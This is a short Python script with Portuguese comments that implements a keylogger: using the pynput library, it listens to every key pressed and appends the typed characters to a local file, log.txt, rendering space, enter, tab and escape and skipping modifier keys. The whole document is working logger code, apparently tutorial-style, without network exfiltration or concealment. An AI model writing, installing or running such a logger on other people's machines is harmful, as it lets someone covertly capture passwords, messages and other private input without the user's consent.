#0. Importa a biblioteca pynput e prepara o conjunto de teclas modificadoras a ignorar.
from pynput import keyboard

# Conjunto de teclas especiais que nao produzem texto diretamente e serao ignoradas.
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

#1. Funcao chamada automaticamente sempre que uma tecla for pressionada.
def on_press(key):
    try:
        # Para teclas normais, key.char contem o caractere digitado.
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        # Para teclas especiais, key.char nao existe; a tecla e tratada pelo nome.
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")

#2. Cria o listener do teclado e mantem o programa em execucao enquanto houver eventos.
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()